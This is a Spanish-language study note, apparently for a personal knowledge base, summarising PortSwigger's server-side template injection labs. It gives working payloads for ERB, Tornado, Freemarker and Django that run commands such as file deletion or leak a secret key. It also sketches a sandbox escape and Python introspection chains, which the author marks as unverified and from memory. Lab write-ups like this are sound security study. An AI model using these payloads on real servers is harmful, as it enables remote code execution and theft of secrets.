---
tipo: fuente
autor: "PortSwigger"
url: "https://portswigger.net/web-security/server-side-template-injection"
formato: curso
leido: 
aliases:
  - PortSwigger SSTI
tags:
  - dominio/web
---

# @portswigger-ssti-labs

## De qué va

Academy de PortSwigger, módulo **Server-side template injection**. Siete labs: contexto de texto y de código, identificación por documentación, divulgación de info, sandbox y exploit a medida. Ejes en [[MOC - SSTI]].

## Progresión del módulo

ERB básico (texto) → contexto de código (Tornado) → motor desconocido vía documentación (Freemarker) → lenguaje desconocido con exploit documentado → info disclosure por objetos del usuario (Django) → entorno sandbox (escape) → exploit custom (introspección).

## Labs

### Basic SSTI

> [!example]- Solución
> **Aísla:** contexto de texto, ERB → [[SSTI - de detección a RCE]]
> Plantilla ERB (Ruby). Confirmar con `<%= 7*7 %>` → `49`. RCE: `<%= system('rm /home/carlos/morale.txt') %>`.

^basico-erb

### Basic SSTI, code context

> [!example]- Solución
> **Aísla:** contexto de código, Tornado (Python)
> La entrada va dentro de una expresión del template. Romper el contexto y abrir el propio: con `blog-post-author-display=user.name}}{{7*7}}` confirmar, luego `{%import os%}{{os.system('rm /home/carlos/morale.txt')}}`.

^code-context-tornado

### SSTI using documentation

> [!example]- Solución
> **Aísla:** motor identificado por docs → [[SSTI - identificación del motor]]
> Provocar error para fingerprintear (Freemarker). Leer la doc del motor y construir RCE:
> `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("rm /home/carlos/morale.txt")}`.

^documentacion-freemarker

### SSTI in an unknown language with a documented exploit

> [!warning] Pasos de memoria — verificar contra el lab
> **Aísla:** [[SSTI - identificación del motor]]
> Fingerprint vía payloads poliglotas (Handlebars / Node). Usar el exploit público del motor identificado para `require('child_process').exec(...)` y borrar el archivo objetivo.

^unknown-handlebars

### SSTI with information disclosure via user-supplied objects

> [!example]- Solución
> **Aísla:** info disclosure, Django
> Motor Django. Enumerar objetos y leer la clave secreta: `{{settings.SECRET_KEY}}` (vía filtro de debug, p. ej. `{% debug %}` para descubrir objetos disponibles).

^info-django

### SSTI in a sandboxed environment

> [!warning] Pasos de memoria — verificar contra el lab (expert)
> **Aísla:** escape de sandbox, Freemarker
> El sandbox bloquea `Execute`. Escapar vía introspección de clase de un objeto permitido (`product.getClass().getProtectionDomain()…`) para alcanzar la lectura/ejecución. Objetivo típico: leer un archivo del sistema.

^sandbox-freemarker

### SSTI with a custom exploit

> [!warning] Pasos de memoria — verificar contra el lab (expert)
> **Aísla:** exploit a medida (introspección)
> Sin payload público: construir la cadena desde un objeto base del template subiendo por `__class__ / __mro__ / __subclasses__` (Python) hasta un `Popen`/`os.system` y ejecutar RCE.

^custom-introspeccion

## Qué me llevo

- [ ] Validar → [[SSTI - de detección a RCE]] · [[SSTI - identificación del motor]] (`probado:` → fecha, `contexto: portswigger-academy`)
- [ ] Payloads por motor (ERB, Tornado, Freemarker, Jinja, Django, Handlebars) → [[SSTI - payloads por motor - matriz de referencia]]

## Notas

Los tres últimos (unknown language, sandbox, custom) quedan marcados para verificar: la cadena exacta depende del motor y del objeto base. [[SSTI - lectura sin ejecución]] (no emite telemetría) está documentado en el MOC.
